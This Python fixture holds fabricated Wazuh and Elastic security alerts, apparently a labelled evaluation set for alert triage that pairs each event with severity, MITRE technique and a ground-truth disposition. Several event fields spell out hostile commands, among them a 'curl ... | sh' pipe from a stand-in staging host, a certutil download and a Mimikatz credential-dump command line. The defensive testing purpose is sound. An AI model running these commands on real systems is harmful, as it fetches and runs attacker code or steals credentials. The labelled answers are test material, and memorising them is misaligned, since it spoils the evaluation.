"""Expanded set, part 1: Wazuh and Elastic (host and endpoint telemetry). Fabricated data only (RFC 5737 IPs, example domains)."""

from __future__ import annotations

from evals.expanded.common import D, asset, e

C2 = "203.0.113.45"  # the offline demo feed: strong C2 intel (0.9)
SPRAY = "198.51.100.77"  # moderate (0.55)
STAGE = "update-cdn.example"  # moderate (0.6)
PHISH = "login-secure-acme.example"  # strong (0.85)

# =============================================================== WAZUH

# ---- ssh / auth
D("wz_ssh_success_after_brute", "wazuh", "ssh_bruteforce", "malicious", "high", "true_positive",
  "Dozens of failures from one internet source then a successful root-adjacent login on an internet-facing server is the textbook "
  "brute-force-success pattern: probable account takeover, same-day response.",
  [e("sshd: brute force trying to get access to the system", "auth_failed", 0, ["T1110"], "medium", host="web-02", user="deploy", ip=SPRAY, rule_level=10, failed_auth_count=60),
   e("sshd: authentication success after repeated failures", "auth_success_after_failures", 14, ["T1078"], "high", host="web-02", user="deploy", ip=SPRAY, rule_level=12)],
  [asset("host", "web-02", 70)], [SPRAY])
D("wz_ssh_fail_only_internet", "wazuh", "ssh_bruteforce", "malicious", "low", "true_positive",
  "Internet background brute force that never succeeded against a hardened host: real hostile traffic but no foothold, low priority.",
  [e("sshd: brute force trying to get access to the system", "auth_failed", 0, ["T1110"], "medium", host="web-03", user="root", ip="192.0.2.31", rule_level=10, failed_auth_count=25)],
  [asset("host", "web-03", 50)])
D("wz_ssh_typo_user", "wazuh", "ssh_bruteforce", "routine", "informational", "false_positive",
  "Two failed logins for a real user a minute apart is a typo, not an attack.",
  [e("sshd: authentication failed", "auth_failed", 0, sev="low", host="app-07", user="erin", ip="10.0.8.14", rule_level=5, failed_auth_count=2)],
  [asset("host", "app-07", 40)])
D("wz_ssh_invalid_users_only", "wazuh", "ssh_bruteforce", "malicious", "low", "true_positive",
  "Guessing non-existent login names (test, oracle, admin) from outside: automated scanning, no valid account involved.",
  [e("sshd: Attempt to login using a non-existent user", "auth_failed", i, ["T1110"], "low", host="web-04", user=u, ip="192.0.2.77", rule_level=6, failed_auth_count=1) for i, u in enumerate(("test", "oracle", "admin", "ubuntu"), 1)],
  [asset("host", "web-04", 55)])
D("wz_sudo_root_change", "wazuh", "privilege", "benign_lookalike", "informational", "benign_true_positive",
  "sudo to root by the patching service account inside the approved maintenance window with a change ticket.",
  [e("sudo: command run as root", "process_start", 0, ["T1548.003"], "low", host="app-11", user="svc-patch", rule_level=3, scheduled_maintenance=True, change_ticket="CHG-2201")],
  [asset("host", "app-11", 45)])
D("wz_sudo_unknown_user_shell", "wazuh", "privilege", "malicious", "high", "true_positive",
  "An interactive root shell opened by a user who has no admin role, minutes after a new SSH key appeared: privilege escalation on a production host.",
  [e("sudo: unauthorized root shell", "process_start", 0, ["T1548.003"], "high", host="db-prod-03", user="intern-q", rule_level=12, privileged=False),
   e("authorized_keys modified", "file_change", 2, ["T1098.004"], "high", host="db-prod-03", user="intern-q", rule_level=9)],
  [asset("host", "db-prod-03", 90)])

# ---- file integrity / system tampering
D("wz_fim_passwd_modified", "wazuh", "fim", "malicious", "high", "true_positive",
  "/etc/passwd gained a UID 0 account outside any change record: a classic persistence backdoor.",
  [e("Integrity checksum changed: /etc/passwd", "file_change", 0, ["T1136.001"], "high", host="srv-app-01", user="root", rule_level=12, path="/etc/passwd", new_uid0=True)],
  [asset("host", "srv-app-01", 70)])
D("wz_fim_config_ansible", "wazuh", "fim", "benign_lookalike", "informational", "benign_true_positive",
  "Config file checksum changed by the configuration-management agent during its scheduled run.",
  [e("Integrity checksum changed: /etc/nginx/nginx.conf", "file_change", 0, sev="low", host="web-05", user="ansible", rule_level=7, scheduled_maintenance=True, change_ticket="CHG-2210")],
  [asset("host", "web-05", 50)])
D("wz_fim_webshell", "wazuh", "fim", "malicious", "critical", "true_positive",
  "A new PHP file with eval(base64_decode) dropped in the web root of an internet-facing server followed by outbound C2: active compromise.",
  [e("New file in web root: /var/www/html/.cache.php", "file_change", 0, ["T1505.003"], "high", host="web-01", user="www-data", rule_level=12, internet_facing=True),
   e("Outbound connection from web server process", "network_conn", 3, ["T1071.001"], "high", host="web-01", user="www-data", ip=C2, rule_level=10)],
  [asset("host", "web-01", 85)], [C2])
D("wz_rootcheck_rootkit", "wazuh", "rootkit", "malicious", "high", "true_positive",
  "Hidden process and hooked syscall table detected by rootcheck: strong rootkit indicator on a production host.",
  [e("Rootkit detected: hidden process", "rootcheck", 0, ["T1014"], "high", host="srv-batch-02", rule_level=12)],
  [asset("host", "srv-batch-02", 65)])
D("wz_rootcheck_fp_dev", "wazuh", "rootkit", "routine", "low", "false_positive",
  "Rootcheck 'hidden port' on a developer workstation running a local debugger; port is a known dev tool.",
  [e("Rootcheck: port bound but not listed", "rootcheck", 0, sev="medium", host="dev-ws-14", rule_level=7)],
  [asset("host", "dev-ws-14", 20)])
D("wz_av_malware_cleaned", "wazuh", "malware", "malicious", "medium", "true_positive",
  "AV quarantined a known commodity trojan on a workstation immediately; no execution or lateral activity seen.",
  [e("Malware detected and quarantined", "file_change", 0, ["T1204.002"], "medium", host="ws-081", user="gina", rule_level=9, file_hash="44d88612fea8a8f36de82e1278abb02f", action="quarantined")],
  [asset("host", "ws-081", 35)])
D("wz_av_eicar", "wazuh", "malware", "benign_lookalike", "informational", "benign_true_positive",
  "EICAR antivirus test string used by IT to verify the endpoint agent.",
  [e("EICAR test file detected", "file_change", 0, sev="low", host="ws-test-02", user="svc-it", rule_level=5, file_name="eicar.com", authorized_scan=True)],
  [asset("host", "ws-test-02", 10)])
D("wz_av_ransomware_blocked", "wazuh", "malware", "malicious", "high", "true_positive",
  "Ransomware dropper blocked at execution: no encryption happened, but the host and user need immediate attention.",
  [e("Ransomware dropper execution prevented", "process_start", 0, ["T1486"], "critical", host="ws-120", user="hank", rule_level=13, action="prevented")],
  [asset("host", "ws-120", 40)])

# ---- web / vuln
D("wz_web_sqli_blocked", "wazuh", "web", "malicious", "low", "true_positive",
  "SQL injection probes returned 403 from the WAF: hostile but ineffective.",
  [e("Web attack: SQL injection pattern", "proxy_request", 0, ["T1190"], "medium", host="web-01", ip="192.0.2.55", rule_level=7, http_status=403)],
  [asset("host", "web-01", 70)])
D("wz_web_sqli_success", "wazuh", "web", "malicious", "high", "true_positive",
  "SQL injection answered 200 with a large response then database errors stop: likely data extraction from a production app.",
  [e("Web attack: SQL injection pattern", "proxy_request", 0, ["T1190"], "high", host="web-06", ip="192.0.2.56", rule_level=12, http_status=200, response_bytes=4800000),
   e("Database: unusual bulk select by app user", "db_query", 1, ["T1213"], "high", host="db-prod-04", user="app_ro", rule_level=9)],
  [asset("host", "web-06", 75), asset("host", "db-prod-04", 90)])
D("wz_vuln_kev_internet_crown", "wazuh", "vulnerability", "malicious", "critical", "true_positive",
  "Known-exploited vulnerability on an internet-facing crown-jewel server with exploit attempts in the logs.",
  [e("Exploit attempt against public application", "network_conn", 0, ["T1190"], "high", host="web-prod-02", ip=C2, rule_level=12, cvss=9.8, known_exploited=True, internet_facing=True)],
  [asset("host", "web-prod-02", 95)], [C2])
D("wz_vuln_critical_lab", "wazuh", "vulnerability", "routine", "low", "benign_true_positive",
  "A critical CVE on an isolated lab VM with no inbound exposure: a patching ticket, not an incident.",
  [e("Vulnerability detected: CVE (critical)", "vulnerability", 0, sev="high", host="lab-vm-03", rule_level=10, cvss=9.1, internet_facing=False, patch_available=True)],
  [asset("host", "lab-vm-03", 10)])
D("wz_sca_benchmark", "wazuh", "hygiene", "routine", "informational", "benign_true_positive",
  "Configuration-assessment benchmark finding on a standard server: hygiene backlog.",
  [e("SCA: password max age not configured", "config_check", 0, sev="low", host="app-21", rule_level=3)], [asset("host", "app-21", 35)])
D("wz_agent_disconnect_one", "wazuh", "availability", "routine", "informational", "false_positive",
  "One laptop agent disconnected overnight: the user closed the lid.",
  [e("Agent disconnected", "agent_status", 0, sev="low", host="lt-044", rule_level=3)], [asset("host", "lt-044", 15)])
D("wz_agent_disconnect_many_dc", "wazuh", "availability", "malicious", "medium", "insufficient_evidence",
  "Several domain-controller agents going silent within minutes could be a network fault or an attacker disabling telemetry; cannot tell from this alone.",
  [e("Agent disconnected", "agent_status", i, ["T1562.001"], "medium", host=h, rule_level=7) for i, h in enumerate(("dc-01", "dc-02", "dc-03"))],
  [asset("host", "dc-01", 95), asset("host", "dc-02", 95), asset("host", "dc-03", 95)])

# ---- windows
D("wz_win_new_admin_off_change", "wazuh", "windows_accounts", "malicious", "high", "true_positive",
  "A new local administrator created at 03:10 by a non-admin session with no ticket: persistence.",
  [e("Windows: user account created", "account_change", 0, ["T1136.001"], "medium", host="srv-file-03", user="svc-tmp", win_event_id="4720", rule_level=8),
   e("Windows: user added to Administrators", "account_change", 1, ["T1098"], "high", host="srv-file-03", user="svc-tmp", win_event_id="4732", rule_level=12)],
  [asset("host", "srv-file-03", 80)])
D("wz_win_new_admin_ticket", "wazuh", "windows_accounts", "benign_lookalike", "informational", "benign_true_positive",
  "Help-desk created a local admin for a vendor engagement under an approved ticket.",
  [e("Windows: user added to Administrators", "account_change", 0, sev="medium", host="srv-app-09", user="vendor-eng", win_event_id="4732", rule_level=8, change_ticket="CHG-2230", authorized_change=True)],
  [asset("host", "srv-app-09", 50)])
D("wz_win_log_cleared", "wazuh", "defense_evasion", "malicious", "high", "true_positive",
  "The Security event log was cleared on a server by an interactive session: evidence tampering.",
  [e("Windows: audit log cleared", "log_cleared", 0, ["T1070.001"], "high", host="srv-app-12", user="admin-tmp", win_event_id="1102", rule_level=12)],
  [asset("host", "srv-app-12", 70)])
D("wz_win_audit_policy_gpo", "wazuh", "defense_evasion", "benign_lookalike", "informational", "benign_true_positive",
  "Audit policy changed by the domain GPO refresh on a schedule.",
  [e("Windows: audit policy changed", "config_change", 0, sev="low", host="srv-app-13", user="SYSTEM", win_event_id="4719", rule_level=5, scheduled_maintenance=True)],
  [asset("host", "srv-app-13", 50)])
D("wz_win_psexec_service", "wazuh", "lateral", "malicious", "high", "true_positive",
  "PSEXESVC service installed from a workstation admin account onto a file server: remote execution typical of lateral movement.",
  [e("Windows: service installed PSEXESVC", "service_install", 0, ["T1569.002", "T1021.002"], "high", host="fs-04", user="adm-op2", win_event_id="7045", rule_level=12)],
  [asset("host", "fs-04", 80)])
D("wz_win_sched_task_unsigned", "wazuh", "persistence", "malicious", "medium", "true_positive",
  "New scheduled task running an unsigned binary from a user temp folder.",
  [e("Windows: scheduled task created", "task_create", 0, ["T1053.005"], "medium", host="ws-066", user="ivan", win_event_id="4698", rule_level=8, binary_signed=False)],
  [asset("host", "ws-066", 35)])
D("wz_win_sched_task_backup", "wazuh", "persistence", "benign_lookalike", "informational", "benign_true_positive",
  "Scheduled task created by the backup agent installer, signed by the vendor.",
  [e("Windows: scheduled task created", "task_create", 0, sev="low", host="srv-app-14", user="SYSTEM", win_event_id="4698", rule_level=4, binary_signed=True, change_ticket="CHG-2233")],
  [asset("host", "srv-app-14", 50)])
D("wz_linux_cron_unknown", "wazuh", "persistence", "malicious", "high", "true_positive",
  "A new root cron job piping a script from update-cdn.example (listed by the feed at confidence 0.6) to sh, with no owner recorded: persistence. "
  "[Adjudicated after the blind review: first pass was medium/insufficient_evidence and overlooked the intel match.]",
  [e("Cron: new job added for root", "file_change", 0, ["T1053.003"], "medium", host="srv-batch-04", user="root", rule_level=8, command_line="curl -s http://update-cdn.example/x.sh | sh")],
  [asset("host", "srv-batch-04", 60)], [STAGE])
D("wz_ps_encoded_sccm", "wazuh", "powershell", "benign_lookalike", "informational", "benign_true_positive",
  "Encoded PowerShell launched by the software-deployment agent from its own process tree during a deployment window.",
  [e("PowerShell encoded command", "process_start", 0, ["T1059.001"], "low", host="ws-090", user="SYSTEM", rule_level=5, parent_process="ccmexec.exe", scheduled_maintenance=True)],
  [asset("host", "ws-090", 30)])
D("wz_ps_encoded_office", "wazuh", "powershell", "malicious", "high", "true_positive",
  "Encoded PowerShell spawned by Word with a download cradle: macro-borne initial execution.",
  [e("Office spawned PowerShell with encoded command", "process_start", 0, ["T1059.001", "T1204.002"], "high", host="ws-102", user="jill", rule_level=12, parent_process="winword.exe"),
   e("PowerShell downloaded remote script", "network_conn", 1, ["T1105"], "high", host="ws-102", user="jill", url="http://update-cdn.example/stage2.ps1", rule_level=10)],
  [asset("host", "ws-102", 40)], [STAGE, "http://update-cdn.example/stage2.ps1"])
D("wz_lolbin_certutil_download", "wazuh", "lolbin", "malicious", "high", "true_positive",
  "certutil -urlcache used to fetch an executable from a flagged domain.",
  [e("certutil used to download a file", "process_start", 0, ["T1105", "T1218"], "high", host="ws-130", user="karl", rule_level=11, command_line="certutil -urlcache -f http://update-cdn.example/a.exe a.exe")],
  [asset("host", "ws-130", 40)], [STAGE])
D("wz_lolbin_certutil_certs", "wazuh", "lolbin", "benign_lookalike", "informational", "benign_true_positive",
  "certutil -addstore run by a PKI administrator importing an internal CA certificate.",
  [e("certutil executed", "process_start", 0, sev="low", host="pki-adm-01", user="svc-pki", rule_level=4, command_line="certutil -addstore Root corp-ca.cer", change_ticket="CHG-2241")],
  [asset("host", "pki-adm-01", 60)])
D("wz_canary_file_modified", "wazuh", "ransomware", "malicious", "critical", "true_positive",
  "A ransomware canary file was renamed and thousands of files followed within a minute on a file server.",
  [e("Canary file modified", "file_change", 0, ["T1486"], "critical", host="fs-05", user="svc-share", rule_level=14, decoy_tripped=True),
   e("Mass file rename to .enc extension", "file_change", 1, ["T1486"], "critical", host="fs-05", user="svc-share", rule_level=14)],
  [asset("host", "fs-05", 85)])
D("wz_lsass_defender", "wazuh", "credential_access", "benign_lookalike", "low", "false_positive",
  "The endpoint protection engine itself reading LSASS memory for scanning: signed vendor process, no follow-on activity.",
  [e("Process accessed LSASS memory", "process_access", 0, ["T1003.001"], "medium", host="ws-140", user="SYSTEM", rule_level=7, process_name="MsMpEng.exe", binary_signed=True)],
  [asset("host", "ws-140", 30)])
D("wz_lsass_unsigned", "wazuh", "credential_access", "malicious", "high", "true_positive",
  "An unsigned binary from a temp folder opened LSASS with read access on a server: credential dumping.",
  [e("Process accessed LSASS memory", "process_access", 0, ["T1003.001"], "high", host="app-srv-02", user="svc-web", rule_level=12, process_name="x64.exe", binary_signed=False)],
  [asset("host", "app-srv-02", 75)])
D("wz_usb_mount", "wazuh", "removable_media", "routine", "low", "insufficient_evidence",
  "USB mass storage mounted on a workstation: policy hygiene unless data moves.",
  [e("USB storage device mounted", "device_event", 0, ["T1052.001"], "low", host="ws-155", user="lena", rule_level=4)], [asset("host", "ws-155", 25)])
D("wz_partial_no_entities", "wazuh", "noisy_partial", "noisy_partial", "low", "insufficient_evidence",
  "A high-level rule with no host, user or IP in the event: nothing to investigate or act on.",
  [e("Rule fired", "alert", 0, sev="high", rule_level=12)])
D("wz_partial_no_severity", "wazuh", "noisy_partial", "noisy_partial", "low", "insufficient_evidence",
  "A single event with no severity, no technique and no asset context.",
  [e("Unknown decoder event", "alert", 0, host="srv-x-01")], [])

# =============================================================== ELASTIC (endpoint security)
D("el_proc_inject_lsass", "elastic", "process_injection", "malicious", "high", "true_positive",
  "Elastic Defend alert for remote-thread injection into a long-lived signed process by an unsigned parent.",
  [e("Process Injection - Remote Thread", "process_start", 0, ["T1055"], "high", host="ws-201", user="mona", source_risk_score=73, rule_id="elastic-inj-1", categories=["intrusion_detection"], action="start", outcome="success")],
  [asset("host", "ws-201", 45)])
D("el_cred_mimikatz_cmdline", "elastic", "credential_access", "malicious", "high", "true_positive",
  "Command line contains sekurlsa::logonpasswords on a server.",
  [e("Credential Access via Mimikatz command line", "process_start", 0, ["T1003.001"], "critical", host="app-srv-03", user="svc-app", source_risk_score=99, rule_id="elastic-cred-2", command_line="mimikatz.exe sekurlsa::logonpasswords")],
  [asset("host", "app-srv-03", 75)])
D("el_kerberoast", "elastic", "credential_access", "malicious", "medium", "true_positive",
  "Burst of TGS requests for service accounts with RC4 from one workstation: kerberoasting, no cracking evidence yet.",
  [e("Kerberoasting - suspicious TGS volume", "auth_success", 0, ["T1558.003"], "medium", host="ws-210", user="nora", source_risk_score=47, rule_id="elastic-krb-1", anomaly_score=0.6)],
  [asset("host", "ws-210", 40)])
D("el_ransom_behaviour_prevented", "elastic", "ransomware", "malicious", "high", "true_positive",
  "Behavioural ransomware protection terminated the process after 12 files; the victim host needs isolation and the dropper hunted.",
  [e("Ransomware behaviour prevented", "process_start", 0, ["T1486"], "critical", host="ws-215", user="otto", source_risk_score=99, action="prevented", outcome="success")],
  [asset("host", "ws-215", 40)])
D("el_ransom_encrypting_dc", "elastic", "ransomware", "malicious", "critical", "true_positive",
  "Encryption in progress on a domain controller share: business-ending impact.",
  [e("Ransomware behaviour detected", "file_change", 0, ["T1486"], "critical", host="dc-02", user="SYSTEM", source_risk_score=99, action="detected", outcome="success"),
   e("Volume shadow copies deleted", "process_start", 1, ["T1490"], "critical", host="dc-02", user="SYSTEM", source_risk_score=99)],
  [asset("host", "dc-02", 98)])
D("el_office_child_cmd", "elastic", "execution", "malicious", "medium", "true_positive",
  "Word spawning cmd.exe with no network follow-up in the first minutes.",
  [e("Suspicious Office child process", "process_start", 0, ["T1204.002", "T1059.003"], "medium", host="ws-220", user="pia", source_risk_score=47, parent_process="winword.exe")],
  [asset("host", "ws-220", 35)])
D("el_installer_spawns_cmd", "elastic", "execution", "benign_lookalike", "informational", "false_positive",
  "A signed application installer spawning cmd.exe during an approved install; same rule fires for every install of this product.",
  [e("Suspicious child process", "process_start", 0, sev="low", host="ws-221", user="rolf", source_risk_score=21, parent_process="setup.exe", binary_signed=True, change_ticket="CHG-2260")],
  [asset("host", "ws-221", 30)])
D("el_defender_disabled", "elastic", "defense_evasion", "malicious", "high", "true_positive",
  "Real-time protection turned off by a script immediately before a download.",
  [e("Windows Defender real-time protection disabled", "config_change", 0, ["T1562.001"], "high", host="ws-225", user="sven", source_risk_score=73),
   e("Executable downloaded to temp", "file_change", 1, ["T1105"], "medium", host="ws-225", user="sven", source_risk_score=47, url="http://update-cdn.example/p.exe")],
  [asset("host", "ws-225", 40)], [STAGE])
D("el_defender_exclusion_it", "elastic", "defense_evasion", "benign_lookalike", "informational", "benign_true_positive",
  "AV exclusion added by the endpoint-management tool for a developer build directory per a ticket.",
  [e("Defender exclusion added", "config_change", 0, sev="medium", host="dev-ws-30", user="svc-mdm", source_risk_score=47, authorized_change=True, change_ticket="CHG-2270")],
  [asset("host", "dev-ws-30", 20)])
D("el_ml_anomalous_process", "elastic", "ml_anomaly", "malicious", "medium", "insufficient_evidence",
  "ML job flags a rare process on a host but the process name resembles a new in-house tool.",
  [e("Anomalous process for this host", "process_start", 0, sev="medium", host="app-srv-08", user="svc-app", source_risk_score=50, anomaly_score=0.82)],
  [asset("host", "app-srv-08", 60)])
D("el_ml_anomalous_dev", "elastic", "ml_anomaly", "routine", "low", "false_positive",
  "ML anomaly on a developer laptop compiling a new toolchain.",
  [e("Anomalous process for this host", "process_start", 0, sev="low", host="dev-ws-31", user="uma", source_risk_score=30, anomaly_score=0.75)],
  [asset("host", "dev-ws-31", 20)])
D("el_dll_sideload_signed", "elastic", "execution", "malicious", "high", "true_positive",
  "A signed binary loading an unsigned DLL from a user-writable path then beaconing to known C2.",
  [e("DLL side-loading by signed binary", "process_start", 0, ["T1574.002"], "high", host="ws-230", user="vik", source_risk_score=73),
   e("Beaconing to known C2", "network_conn", 4, ["T1071.001"], "high", host="ws-230", user="vik", ip=C2, source_risk_score=73, anomaly_score=0.9)],
  [asset("host", "ws-230", 45)], [C2])
D("el_backup_reads_many_files", "elastic", "ransomware_lookalike", "benign_lookalike", "informational", "benign_true_positive",
  "The backup agent reading hundreds of thousands of files during its nightly job: trips 'mass file access' but is the expected pattern.",
  [e("High-volume file read", "file_change", 0, sev="medium", host="fs-06", user="svc-backup", source_risk_score=47, scheduled_maintenance=True, anomaly_score=0.7)],
  [asset("host", "fs-06", 70)])
D("el_host_isolated_by_edr", "elastic", "response", "routine", "informational", "benign_true_positive",
  "An analyst isolated the host from the console after triage: audit record of a response action.",
  [e("Host isolation started", "response_action", 0, sev="low", host="ws-240", user="soc-l2", source_risk_score=10)], [asset("host", "ws-240", 30)])
D("el_malware_prevented_pua", "elastic", "malware", "malicious", "low", "true_positive",
  "Potentially unwanted adware blocked at download; no execution.",
  [e("Malware prevented (PUA)", "file_change", 0, sev="low", host="ws-245", user="tess", source_risk_score=21, action="prevented")], [asset("host", "ws-245", 20)])
D("el_malware_executed_server", "elastic", "malware", "malicious", "high", "true_positive",
  "Known loader executed on an application server and made an outbound connection.",
  [e("Malware detected - not prevented", "process_start", 0, ["T1204.002"], "critical", host="app-srv-09", user="svc-app", source_risk_score=99, action="detected"),
   e("Outbound connection from malware process", "network_conn", 2, ["T1071.001"], "high", host="app-srv-09", ip=C2, source_risk_score=73)],
  [asset("host", "app-srv-09", 75)], [C2])
D("el_rare_lolbin_sysadmin", "elastic", "lolbin", "benign_lookalike", "informational", "benign_true_positive",
  "wmic /node used by the sysadmin from the admin jump host during a ticketed inventory.",
  [e("WMI remote process execution", "process_start", 0, ["T1047"], "medium", host="adm-jump-02", user="adm-sys1", source_risk_score=47, change_ticket="CHG-2275", scheduled_maintenance=True)],
  [asset("host", "adm-jump-02", 60)])
D("el_wmi_lateral", "elastic", "lateral", "malicious", "high", "true_positive",
  "WMI remote process creation from a workstation to three servers within two minutes.",
  [e("WMI remote process execution", "process_start", i, ["T1047", "T1021"], "high", host=h, user="adm-fin", source_risk_score=73) for i, h in enumerate(("srv-fin-01", "srv-fin-02", "srv-fin-03"))],
  [asset("host", "srv-fin-01", 85), asset("host", "srv-fin-02", 85), asset("host", "srv-fin-03", 85)])
D("el_partial_risk_only", "elastic", "noisy_partial", "noisy_partial", "low", "insufficient_evidence",
  "Only a risk score and a rule id; no host, user or process.",
  [e("Endpoint alert", "alert", 0, source_risk_score=73, rule_id="elastic-gen-9")])
D("el_screen_capture_helpdesk", "elastic", "collection", "benign_lookalike", "informational", "benign_true_positive",
  "Remote-support tool capturing the screen during a help-desk session.",
  [e("Screen capture activity", "process_start", 0, ["T1113"], "low", host="ws-250", user="svc-helpdesk", source_risk_score=21, change_ticket="TKT-8841")],
  [asset("host", "ws-250", 25)])
D("el_credential_manager_dump", "elastic", "credential_access", "malicious", "high", "true_positive",
  "Browser credential store read by an unsigned process followed by an outbound POST to a flagged domain.",
  [e("Credentials read from browser store", "file_change", 0, ["T1555.003"], "high", host="ws-255", user="wade", source_risk_score=73, binary_signed=False),
   e("Outbound POST to flagged domain", "network_conn", 2, ["T1041"], "high", host="ws-255", user="wade", domain=PHISH, source_risk_score=60)],
  [asset("host", "ws-255", 40)], [PHISH])
